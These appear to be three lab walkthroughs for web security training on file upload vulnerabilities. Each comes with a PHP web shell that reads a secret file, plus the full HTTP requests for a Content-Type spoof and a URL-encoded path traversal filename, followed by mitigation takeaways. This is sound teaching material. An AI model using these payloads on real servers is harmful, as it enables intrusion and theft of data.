### [PS-FU-01] Remote code execution via web shell upload

**Scenario:** The application provides an avatar image upload feature (`wiener:peter`) with no validation on uploaded filenames, file types, or contents before storing files on the server's filesystem. Because uploaded files are saved in a web-accessible directory where PHP scripts are executed by the server, uploading a PHP web shell lets you read `/home/carlos/secret` and solve the lab.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a normal image as your avatar, and return to the account page so the avatar loads.
2. In Burp **Proxy > HTTP history**, filter by **Images** (or locate the avatar `GET` request) and send it to Repeater to confirm the upload path (`GET /files/avatars/<filename>`):

```http
GET /files/avatars/avatar.jpg HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

3. Create a PHP file named `exploit.php` that reads `/home/carlos/secret`, and upload it through the avatar upload function:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

4. In Burp Repeater, update the request path to `/files/avatars/exploit.php` and send the request so the server executes the script and returns the secret in the response body, then submit it in the lab banner:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Unrestricted file uploads combined with execution permissions in the storage directory allow attackers to deploy server-side web shells and achieve remote code execution. Validate file types using strict allowlists, store uploads outside the web root or disable script execution in upload directories, and serve user files safely.

---

### [PS-FU-02] Web shell upload via Content-Type restriction bypass

**Scenario:** The application's avatar upload function validates uploaded files solely by checking the `Content-Type` header in the `multipart/form-data` request (allowing image MIME types such as `image/jpeg` or `image/png`) without inspecting the actual file contents or enforcing an extension allowlist. By intercepting the upload request and spoofing the `Content-Type` header to `image/jpeg`, a PHP web shell can be uploaded to `/files/avatars/` and executed to read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`) with Burp Suite proxying traffic, upload a legitimate image as your avatar, and confirm its storage path (`/files/avatars/<filename>`) in **Proxy > HTTP history**.
2. Create a PHP file named `exploit.php` that reads `/home/carlos/secret`, and upload it through the avatar upload form—observing that the server initially rejects the upload because the browser sends `Content-Type: application/x-php` (or `application/octet-stream`):

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. Locate the rejected `POST /my-account/avatar` request in **Proxy > HTTP history**, send it to Repeater, and modify the `Content-Type` header of the `avatar` multipart part from `application/x-php` to `image/jpeg`, then send the request:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="exploit.php"
Content-Type: image/jpeg

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/avatars/exploit.php` in Burp Repeater (or your browser) to execute the uploaded script, read `/home/carlos/secret` from the response body, and submit the solution:

```http
GET /files/avatars/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Trusting client-supplied `Content-Type` headers is ineffective because MIME headers in `multipart/form-data` requests are trivial to forge. Validate uploaded files on the server by checking magic bytes/file signatures, enforcing strict file extension allowlists, renaming uploaded files, and disabling script execution in upload directories.

---

### [PS-FU-03] Web shell upload via path traversal

**Scenario:** The avatar upload feature (`wiener:peter`) stores uploaded files in `/files/avatars/` where script execution is blocked, so requesting `/files/avatars/exploit.php` returns plain text rather than executing PHP. However, the server processes path traversal sequences in the `filename` attribute after stripping raw `../` sequences—allowing URL-encoded traversal (`..%2fexploit.php`) to write the file into the parent `/files/` directory where execution is permitted and read `/home/carlos/secret`.

**Solution:**

1. Log in as `wiener` (`wiener:peter`), upload a normal image as your avatar, return to your account page, and locate the `GET /files/avatars/<image>` and `POST /my-account/avatar` requests in Burp **Proxy > HTTP history**, sending both to Repeater.
2. Upload a PHP file named `exploit.php` that outputs `/home/carlos/secret`, then request `/files/avatars/exploit.php` in Repeater to confirm the server serves the raw PHP source as plain text instead of executing it:

```php
<?php echo file_get_contents('/home/carlos/secret'); ?>

```

3. In the `POST /my-account/avatar` Repeater tab, change `filename="exploit.php"` to `filename="../exploit.php"` and observe that the response reports `avatars/exploit.php` (indicating `../` was stripped), then URL-encode the forward slash as `filename="..%2fexploit.php"` and send:

```http
POST /my-account/avatar HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123
Content-Type: multipart/form-data; boundary=----WebKitFormBoundary12345

------WebKitFormBoundary12345
Content-Disposition: form-data; name="avatar"; filename="..%2fexploit.php"
Content-Type: application/x-php

<?php echo file_get_contents('/home/carlos/secret'); ?>
------WebKitFormBoundary12345--

```

4. Request `/files/exploit.php` (or `/files/avatars/..%2fexploit.php`) in Burp Repeater so the server executes the script from `/files/` and returns Carlos's secret in the response body, then submit it in the lab banner:

```http
GET /files/exploit.php HTTP/1.1
Host: target.web-security-academy.net
Cookie: session=abc123



```

> **Key Takeaway:** Restricting execution only in a specific upload folder fails if path traversal lets files land in a parent or less-restricted directory. Canonicalize and validate filenames safely (or generate server-side filenames), block traversal sequences across all upload paths, and enforce execution restrictions across the entire upload storage tree.

---